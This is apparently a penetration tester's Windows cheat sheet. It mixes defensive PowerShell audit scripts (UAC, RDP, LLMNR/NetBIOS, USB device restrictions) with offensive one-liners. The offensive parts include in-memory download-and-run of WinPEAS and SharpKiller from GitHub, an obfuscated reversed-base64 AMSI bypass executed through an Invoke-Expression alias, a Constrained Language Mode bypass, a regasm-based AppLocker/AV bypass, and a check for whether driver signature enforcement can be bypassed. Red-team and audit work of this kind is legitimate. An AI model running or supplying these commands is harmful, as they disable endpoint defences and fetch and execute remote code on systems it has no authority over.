## Useful Links:

- https://github.com/S3cur3Th1sSh1t/PowerSharpPack/tree/master/PowerSharpBinaries
- https://github.com/LuemmelSec/Client-Checker/blob/main/Client-Checker.ps1
- https://raw.githubusercontent.com/itm4n/PrivescCheck/master/PrivescCheck.ps1
- https://www.ransom-check.de/ransomware-check/ - Test Applocker
- https://github.com/wietze/Invoke-ArgFuscator

## Enumeration
Execute Winpeas
```
$url = "https://github.com/carlospolop/PEASS-ng/releases/latest/download/winPEASany_ofs.exe";$wp=[System.Reflection.Assembly]::Load([byte[]](Invoke-WebRequest "$url" -UseBasicParsing | Select-Object -ExpandProperty Content)); [winPEAS.Program]::Main("")
```

If HVCI and VBS are not set to 2 (Running), DSE can be bypassed since no hypervisor (VTL1) is enforcing kernel code integrity. This allows techniques like BYOVD or direct g_CiOptions patching to disable driver signature enforcement.
```
$dg=Get-CimInstance -Namespace root\Microsoft\Windows\DeviceGuard -ClassName Win32_DeviceGuard;$vbs=@{0='Off';1='Configured';2='Running'};$ci=@{0='Off';1='Audit';2='Enforced'};$svc=@{0='None';1='CredentialGuard';2='HVCI';3='SystemGuard'};Write-Host "VBS:        $($dg.VirtualizationBasedSecurityStatus) ($($vbs[[int]$dg.VirtualizationBasedSecurityStatus])) - Virtualization Based Security, isolates critical OS components via hypervisor`nKMCI:       $($dg.CodeIntegrityPolicyEnforcementStatus) ($($ci[[int]$dg.CodeIntegrityPolicyEnforcementStatus])) - Kernel Mode Code Integrity, enforces driver/kernel code signing`nUMCI:       $($dg.UsermodeCodeIntegrityPolicyEnforcementStatus) ($($ci[[int]$dg.UsermodeCodeIntegrityPolicyEnforcementStatus])) - User Mode Code Integrity, enforces userland binary signing (WDAC)`nConfigured: {$($dg.SecurityServicesConfigured -join ',')} ($(($dg.SecurityServicesConfigured|%{$svc[[int]$_]}) -join ',')) - VBS security services enabled in policy [0=None|1=CredentialGuard (LSASS isolation)|2=HVCI (hypervisor kernel code signing)|3=SystemGuard (DRTM boot integrity)]`nRunning:    {$($dg.SecurityServicesRunning -join ',')} ($(($dg.SecurityServicesRunning|%{$svc[[int]$_]}) -join ',')) - VBS security services currently active [0=None|1=CredentialGuard (blocks credential dumping)|2=HVCI (blocks unsigned drivers/BYOVD)|3=SystemGuard (blocks bootkits)]";if($dg.SecurityServicesRunning -notcontains 2 -and $dg.VirtualizationBasedSecurityStatus -ne 2){Write-Host "`n[+] DSE bypass feasible: HVCI not running, no hypervisor (VTL1) enforcing kernel code integrity" -ForegroundColor Green}else{Write-Host "`n[-] DSE bypass blocked: HVCI active, hypervisor (VTL1) enforces kernel code integrity" -ForegroundColor Red}
```

## Amsibypasses
Execute SharpKiller
```
$86d9x07c1yiOz3Vwu = "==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" ;$3f5GlUrCa89 = $86d9x07c1yiOz3Vwu.ToCharArray() ; [array]::Reverse($3f5GlUrCa89) ; $86d9x07c1yiOz3Vwu -join $3f5GlUrCa89 2>&1> $null ;$965Ef2tUn0D7RS3 = "INV"+"OKE"+"-Ex"+"pRE"+"SsI"+"On" ; New-ALIAS -nAme u7kryX -valUE $965eF2tun0D7RS3 -FORce ;$2AMEAXIt83ldRy9N = [sySTeM.TeXt.ENCoDInG]::UTf8.gETStRinG([syStEm.CoNvERT]::FROmbaSE64STrING("$3f5GlURcA89")) ; u7krYx $2amEAXiT83Ldry9n ;
$url = "https://github.com/S1lkys/SharpKiller/releases/download/1.1/Sharp-Killer.exe"; $cli = New-Object System.Net.WebClient; $sk=[System.Reflection.Assembly]::Load([byte[]]( $cli.DownloadData($url)));$vars = New-Object System.Collections.Generic.List[System.Object];$BindingFlags= [Reflection.BindingFlags] "NonPublic,Static";$sk.EntryPoint.Invoke($null,@(,$passed));
```
## CLM-Bypasses 
Constrained Language Mode Bypass
```
$CurrTemp = $env:temp
$CurrTmp = $env:tmp
$TEMPBypassPath = "C:\windows\temp"
$TMPBypassPath = "C:\windows\temp"

Set-ItemProperty -Path 'hkcu:\Environment' -Name Tmp -Value "$TEMPBypassPath"
Set-ItemProperty -Path 'hkcu:\Environment' -Name Temp -Value "$TMPBypassPath"

Invoke-WmiMethod -Class win32_process -Name create -ArgumentList "Powershell.exe"
sleep 5

```

CLM-Bypass und AV-Bypass mit psdl.dll und Process Mitigation Policy - MicrosoftSignedOnly
```
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\regasm.exe /U psdl.dll
```
Powershell Logging
```
[ref].Assembly.GetType('System.Management.Automation.Utils').GetField('cachedGroupPolicySettings','NonPublic,Static').GetValue("")
```
LanguageMode
```
$ExecutionContext.SessionState.LanguageMode 
```

LSA-Schutz PPL und Credentialguard- Flags: RunAsPPL & LsaCfgFlags
```
reg query HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Lsa
```

- RunAsPPL=0 – LSA Protection is disabled and LSASS runs unprotected;
- RunAsPPL=1 – LSA Protection is enabled with UEFI lock;
- RunAsPPL=2 – LSA Protection is enabled without UEFI lock.

When LSA Protection is enabled with UEFI lock (RunAsPPL=1), the state of the protection is stored in a UEFI variable, i.e. in the machine’s firmware. Therefore, any subsequent modification of the setting in the registry has no effect on the protection; it will remain active. On the other hand, when LSA Protection is enabled without UEFI lock (RunAsPPL=2), it will be disabled after a reboot as soon as RunAsPPL is set to 0 or deleted.

## Domain Cached Credentials 
```
$regPath = "HKLM:\Software\Microsoft\Windows NT\CurrentVersion\Winlogon"
$regKey = "CachedLogonsCount"
$cachedLogonsCount = Get-ItemProperty -Path $regPath -Name $regKey
Write-Output "CachedLogonsCount: $($cachedLogonsCount.$regKey)"
```

## UAC Hardening
```
$hostname = hostname
$key = "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System"

$checks = @(
    @{ Name = "FilterAdministratorToken";     Expected = 1; Desc = "Admin Approval Mode for the Built-in Administrator account (FilterAdministratorToken)" }
    @{ Name = "EnableUIADesktopToggle";        Expected = 0; Desc = "Allow UIAccess applications to prompt for elevation without using the secure desktop (EnableUIADesktopToggle)" }
    @{ Name = "ConsentPromptBehaviorAdmin";    Expected = 1; Desc = "Behavior of the elevation prompt for administrators in Admin Approval Mode (ConsentPromptBehaviorAdmin)" }
    @{ Name = "ConsentPromptBehaviorUser";     Expected = 0; Desc = "Behavior of the elevation prompt for standard users (ConsentPromptBehaviorUser)" }
    @{ Name = "EnableInstallerDetection";      Expected = 1; Desc = "Detect application installations and prompt for elevation (EnableInstallerDetection)" }
    @{ Name = "ValidateAdminCodeSignatures";   Expected = 1; Desc = "Only elevate executables that are signed and validated (ValidateAdminCodeSignatures)" }
    @{ Name = "EnableSecureUIAPaths";          Expected = 1; Desc = "Only elevate UIAccess applications that are installed in secure locations (EnableSecureUIAPaths)" }
    @{ Name = "EnableLUA";                     Expected = 1; Desc = "Admin Approval Mode for the Built-in Administrator account (EnableLUA)" }
    @{ Name = "PromptOnSecureDesktop";         Expected = 1; Desc = "Switch to the secure desktop when prompting for elevation (PromptOnSecureDesktop)" }
    @{ Name = "EnableVirtualization";          Expected = 1; Desc = "Virtualize file and registry write failures to per-user locations (EnableVirtualization)" }
)

Write-Host "============================================"
Write-Host " UAC Hardening Audit - $hostname"
Write-Host " $((Get-Date).ToString('yyyy-MM-dd HH:mm:ss'))"
Write-Host "============================================"
Write-Host ""

foreach ($check in $checks) {
    $val = (Get-ItemProperty -Path $key -Name $check.Name -ErrorAction SilentlyContinue).($check.Name)
    if ($null -eq $val) {
        $status = "FAIL"
        $detail = "Not set (Expected: $($check.Expected))"
    } elseif ($val -eq $check.Expected) {
        $status = "PASS"
        $detail = "Value: $val"
    } else {
        $status = "FAIL"
        $detail = "Value: $val (Expected: $($check.Expected))"
    }
    Write-Host "[$status] $($check.Desc)"
    Write-Host "        Current: $detail"
    Write-Host ""
}
```
## Check RDP
```
$hostname = hostname
$rdpTcpKey = "HKLM:\SYSTEM\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp"
$tsKey     = "HKLM:\SYSTEM\CurrentControlSet\Control\Terminal Server"
$fipsKey   = "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa\FipsAlgorithmPolicy"

Write-Host "============================================"
Write-Host " RDP Security Audit - $hostname"
Write-Host " $((Get-Date).ToString('yyyy-MM-dd HH:mm:ss'))"
Write-Host "============================================"
Write-Host ""

# --- 1. NLA (Network Level Authentication) ---
Write-Host "--- [1] Network Level Authentication (NLA) ---"
Write-Host "Registry: $rdpTcpKey\UserAuthentication"
$nla = (Get-ItemProperty -Path $rdpTcpKey -Name "UserAuthentication" -ErrorAction SilentlyContinue).UserAuthentication
if ($null -eq $nla) {
    Write-Host "[INFO] UserAuthentication key not found. RDP may be disabled."
    Write-Host "       Current: Not set"
} elseif ($nla -eq 1) {
    Write-Host "[PASS] NLA is enforced."
    Write-Host "       Current: $nla"
} else {
    Write-Host "[FAIL] NLA is NOT enforced."
    Write-Host "       Current: $nla (Expected: 1)"
}
Write-Host ""

# --- 2. SSL/TLS Transport Security Layer ---
Write-Host "--- [2] SSL/TLS Enforcement (Security Layer) ---"
Write-Host "Registry: $rdpTcpKey\SecurityLayer"
$secLayer = (Get-ItemProperty -Path $rdpTcpKey -Name "SecurityLayer" -ErrorAction SilentlyContinue).SecurityLayer
# 0 = RDP Security Layer, 1 = Negotiate, 2 = SSL/TLS
if ($null -eq $secLayer) {
    Write-Host "[INFO] SecurityLayer key not found."
    Write-Host "       Current: Not set"
} elseif ($secLayer -eq 2) {
    Write-Host "[PASS] SSL/TLS is enforced (SecurityLayer = 2)."
    Write-Host "       Current: $secLayer"
} elseif ($secLayer -eq 1) {
    Write-Host "[WARN] SecurityLayer is set to Negotiate (1). SSL is preferred but not enforced."
    Write-Host "       Current: $secLayer (Expected: 2)"
} else {
    Write-Host "[FAIL] RDP Security Layer only (no SSL/TLS)."
    Write-Host "       Current: $secLayer (Expected: 2)"
}
Write-Host ""

# --- 3. Encryption Level ---
Write-Host "--- [3] Encryption Level ---"
Write-Host "Registry: $rdpTcpKey\MinEncryptionLevel"
$encLevel = (Get-ItemProperty -Path $rdpTcpKey -Name "MinEncryptionLevel" -ErrorAction SilentlyContinue).MinEncryptionLevel
# 1 = Low, 2 = Client Compatible, 3 = High, 4 = FIPS Compliant
$fipsEnabled = (Get-ItemProperty -Path $fipsKey -Name "Enabled" -ErrorAction SilentlyContinue).Enabled
if ($null -eq $encLevel) {
    Write-Host "[INFO] MinEncryptionLevel key not found."
    Write-Host "       Current: Not set"
} elseif ($encLevel -ge 3) {
    $label = if ($encLevel -eq 4) { "FIPS Compliant" } else { "High" }
    Write-Host "[PASS] Encryption Level is '$label' ($encLevel)."
    Write-Host "       Current: $encLevel"
} else {
    $label = if ($encLevel -eq 1) { "Low" } else { "Client Compatible" }
    Write-Host "[FAIL] Encryption Level is '$label' ($encLevel). Expected: 3 (High) or 4 (FIPS)."
    Write-Host "       Current: $encLevel (Expected: >= 3)"
}
if ($fipsEnabled -eq 1) {
    Write-Host "[INFO] FIPS Algorithm Policy is globally enabled."
}
Write-Host ""

# --- 4. RDP Service Network Restriction (Firewall) ---
Write-Host "--- [4] RDP Firewall Scope Restriction ---"
$rules = Get-NetFirewallRule -DisplayGroup "Remote Desktop" -ErrorAction SilentlyContinue |
         Where-Object { $_.Enabled -eq "True" -and $_.Direction -eq "Inbound" }
if ($null -eq $rules -or $rules.Count -eq 0) {
    Write-Host "[INFO] No enabled inbound RDP firewall rules found. RDP may be blocked entirely."
} else {
    foreach ($rule in $rules) {
        $filter  = $rule | Get-NetFirewallAddressFilter
        $rAddr   = $filter.RemoteAddress
        Write-Host "[RULE] '$($rule.DisplayName)' (Action: $($rule.Action))"
        if ($rAddr -contains "Any" -or $rAddr -contains "*") {
            Write-Host "[FAIL] Remote scope: ANY. RDP is reachable from all networks."
            Write-Host "       Expected: Restricted to specific subnets or IPs."
        } else {
            Write-Host "[PASS] Remote scope restricted to: $($rAddr -join ', ')"
        }
    }
}
Write-Host ""

# --- 5. Allowed RDP Users ---
Write-Host "--- [5] Users Allowed to Log On via RDP ---"
$rdpGroup   = "Remote Desktop Users"
$members    = Get-LocalGroupMember -Group $rdpGroup -ErrorAction SilentlyContinue
$rdpEnabled = (Get-ItemProperty -Path $tsKey -Name "fDenyTSConnections" -ErrorAction SilentlyContinue).fDenyTSConnections

if ($rdpEnabled -eq 1) {
    Write-Host "[INFO] RDP is disabled (fDenyTSConnections = 1)."
} else {
    Write-Host "[INFO] RDP is enabled (fDenyTSConnections = 0)."
}

Write-Host "[INFO] Members of '$rdpGroup':"
if ($null -eq $members -or $members.Count -eq 0) {
    Write-Host "       (none) - Only local Administrators can connect via RDP."
} else {
    foreach ($m in $members) {
        Write-Host "       $($m.ObjectClass): $($m.Name)"
    }
    # Check for overly broad group membership
    $broad = $members | Where-Object {
        $_.Name -match "(?i)(Everyone|Authenticated Users|Domain Users|Jeder|Authentifizierte Benutzer|Domaenen-Benutzer|Domänen-Benutzer)"
    }
    if ($broad) {
        Write-Host "[FAIL] Overly broad group detected: $($broad.Name -join ', ')"
        Write-Host "       Expected: Only explicitly named users or restricted groups."
    } else {
        Write-Host "[PASS] No overly broad groups found in '$rdpGroup'."
    }
}
Write-Host ""
Write-Host "============================================"
Write-Host " Audit Complete"
Write-Host "============================================"
```

## Check LLMNR / Netbios / mDNS
```
$hostname = hostname
Write-Host "============================================"
Write-Host " LLMNR / mDNS / NetBIOS Audit - $hostname"
Write-Host " $((Get-Date).ToString('yyyy-MM-dd HH:mm:ss'))"
Write-Host "============================================"
Write-Host ""

# LLMNR
$llmnrKey = "HKLM:\SOFTWARE\Policies\Microsoft\Windows NT\DNSClient"
$llmnrName = "EnableMulticast"
Write-Host "Registry: $llmnrKey\$llmnrName"
$llmnrVal = (Get-ItemProperty -Path $llmnrKey -Name $llmnrName -ErrorAction SilentlyContinue).$llmnrName
if ($null -eq $llmnrVal) {
    Write-Host "[FAIL] LLMNR: Registry key not found. LLMNR is active by default."
    Write-Host "        Current: Not set (Expected: 0)"
} elseif ($llmnrVal -eq 0) {
    Write-Host "[PASS] LLMNR is disabled."
    Write-Host "        Current: Value: $llmnrVal"
} else {
    Write-Host "[FAIL] LLMNR is active."
    Write-Host "        Current: Value: $llmnrVal (Expected: 0)"
}
Write-Host ""

# mDNS
$mdnsKey = "HKLM:\SYSTEM\CurrentControlSet\Services\Dnscache\Parameters"
$mdnsName = "EnableMDNS"
Write-Host "Registry: $mdnsKey\$mdnsName"
$mdnsVal = (Get-ItemProperty -Path $mdnsKey -Name $mdnsName -ErrorAction SilentlyContinue).$mdnsName
if ($null -eq $mdnsVal) {
    Write-Host "[FAIL] mDNS: Registry key not found. mDNS is active by default."
    Write-Host "        Current: Not set (Expected: 0)"
} elseif ($mdnsVal -eq 0) {
    Write-Host "[PASS] mDNS is disabled."
    Write-Host "        Current: Value: $mdnsVal"
} else {
    Write-Host "[FAIL] mDNS is active."
    Write-Host "        Current: Value: $mdnsVal (Expected: 0)"
}
Write-Host ""

# NetBIOS
Write-Host "NetBIOS per Adapter (0=Default/Active, 1=Enabled, 2=Disabled):"
Write-Host "Source: Win32_NetworkAdapterConfiguration.TcpipNetbiosOptions"
Write-Host ""
$adapters = Get-CimInstance Win32_NetworkAdapterConfiguration | Where-Object { $_.TcpipNetbiosOptions -ne $null }
if ($adapters.Count -eq 0) {
    Write-Host "[INFO] No adapters with NetBIOS configuration found."
} else {
    foreach ($adapter in $adapters) {
        $nbVal = $adapter.TcpipNetbiosOptions
        if ($nbVal -eq 2) {
            Write-Host "[PASS] $($adapter.Description)"
            Write-Host "        Current: Value: $nbVal (Disabled)"
        } else {
            Write-Host "[FAIL] $($adapter.Description)"
            Write-Host "        Current: Value: $nbVal (Expected: 2)"
        }
        Write-Host ""
    }
}
```
## Plug & Pwn 
```
$hostname = hostname
$restrictionsKey = "HKLM:\SOFTWARE\Policies\Microsoft\Windows\DeviceInstall\Restrictions"
$coInstallerKey  = "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Device Installer"

Write-Host "============================================"
Write-Host " Device Installation Restrictions Audit - $hostname"
Write-Host " $((Get-Date).ToString('yyyy-MM-dd HH:mm:ss'))"
Write-Host "============================================"
Write-Host ""

# --- 1. DenyDeviceClasses ---
Write-Host "--- [1] DenyDeviceClasses ---"
Write-Host "Registry: $restrictionsKey\DenyDeviceClasses"
$val = (Get-ItemProperty -Path $restrictionsKey -Name "DenyDeviceClasses" -ErrorAction SilentlyContinue).DenyDeviceClasses
if ($null -eq $val) {
    Write-Host "[FAIL] Not configured. No device classes are blocked."
} else {
    Write-Host "[PASS] DenyDeviceClasses is configured."
    Write-Host "       Current: $val"
}
Write-Host ""

# --- 2. DenyDeviceIDs ---
Write-Host "--- [2] DenyDeviceIDs ---"
Write-Host "Registry: $restrictionsKey\DenyDeviceIDs"
$val = (Get-ItemProperty -Path $restrictionsKey -Name "DenyDeviceIDs" -ErrorAction SilentlyContinue).DenyDeviceIDs
if ($null -eq $val) {
    Write-Host "[FAIL] Not configured. No device IDs are blocked."
} else {
    Write-Host "[PASS] DenyDeviceIDs is configured."
    Write-Host "       Current: $val"
}
Write-Host ""

# --- 3. DenyInstanceIDs ---
Write-Host "--- [3] DenyInstanceIDs ---"
Write-Host "Registry: $restrictionsKey\DenyInstanceIDs"
$val = (Get-ItemProperty -Path $restrictionsKey -Name "DenyInstanceIDs" -ErrorAction SilentlyContinue).DenyInstanceIDs
if ($null -eq $val) {
    Write-Host "[FAIL] Not configured. No device instance IDs are blocked."
} else {
    Write-Host "[PASS] DenyInstanceIDs is configured."
    Write-Host "       Current: $val"
}
Write-Host ""

# --- 4. DenyRemovableDevices ---
Write-Host "--- [4] DenyRemovableDevices ---"
Write-Host "Registry: $restrictionsKey\DenyRemovableDevices"
$val = (Get-ItemProperty -Path $restrictionsKey -Name "DenyRemovableDevices" -ErrorAction SilentlyContinue).DenyRemovableDevices
if ($null -eq $val) {
    Write-Host "[FAIL] Not configured. Removable devices are not blocked."
} else {
    Write-Host "[PASS] DenyRemovableDevices is configured."
    Write-Host "       Current: $val"
}
Write-Host ""

# --- 5. AllowDenyLayered ---
Write-Host "--- [5] AllowDenyLayered ---"
Write-Host "Registry: $restrictionsKey\AllowDenyLayered"
$val = (Get-ItemProperty -Path $restrictionsKey -Name "AllowDenyLayered" -ErrorAction SilentlyContinue).AllowDenyLayered
if ($null -eq $val) {
    Write-Host "[FAIL] Not configured. Layered evaluation of Allow/Deny policies is not active."
} else {
    Write-Host "[PASS] AllowDenyLayered is configured."
    Write-Host "       Current: $val"
}
Write-Host ""

# --- 6. DisableCoInstallers ---
Write-Host "--- [6] DisableCoInstallers ---"
Write-Host "Registry: $coInstallerKey\DisableCoInstallers"
$val = (Get-ItemProperty -Path $coInstallerKey -Name "DisableCoInstallers" -ErrorAction SilentlyContinue).DisableCoInstallers
if ($null -eq $val -or $val -eq 0) {
    Write-Host "[FAIL] Co-Installers are enabled. Driver co-installers run as SYSTEM during PnP installation."
    Write-Host "       Current: $(if ($null -eq $val) { 'Not set' } else { $val }) (Expected: 1)"
} else {
    Write-Host "[PASS] Co-Installers are disabled."
    Write-Host "       Current: $val"
}
Write-Host ""

# --- Summary ---
$keyExists = Test-Path $restrictionsKey
if (-not $keyExists) {
    Write-Host "[CRITICAL] Restrictions registry key does not exist. No device installation restrictions are in place."
} else {
    $denyPolicies = @("DenyDeviceClasses", "DenyDeviceIDs", "DenyInstanceIDs", "DenyRemovableDevices")
    $anyDeny = $false
    foreach ($p in $denyPolicies) {
        if ($null -ne (Get-ItemProperty -Path $restrictionsKey -Name $p -ErrorAction SilentlyContinue).$p) {
            $anyDeny = $true
            break
        }
    }
    if (-not $anyDeny) {
        Write-Host "[CRITICAL] No Deny policy is defined. Installation of arbitrary USB devices and drivers is unrestricted."
    }
}
Write-Host ""
Write-Host "============================================"
Write-Host " Audit Complete"
Write-Host "============================================"
```

## Applocker + CLM + AV Bypass through MSIX Package
1. Copy MSIX-Applocker-Bypass_1.0.20.0_x64_Debug.msix to writable folder
2. Start a new CMD terminal
3. Install package
4. It should attach to the CMD Terminal and spwan a new PowerShell terminal
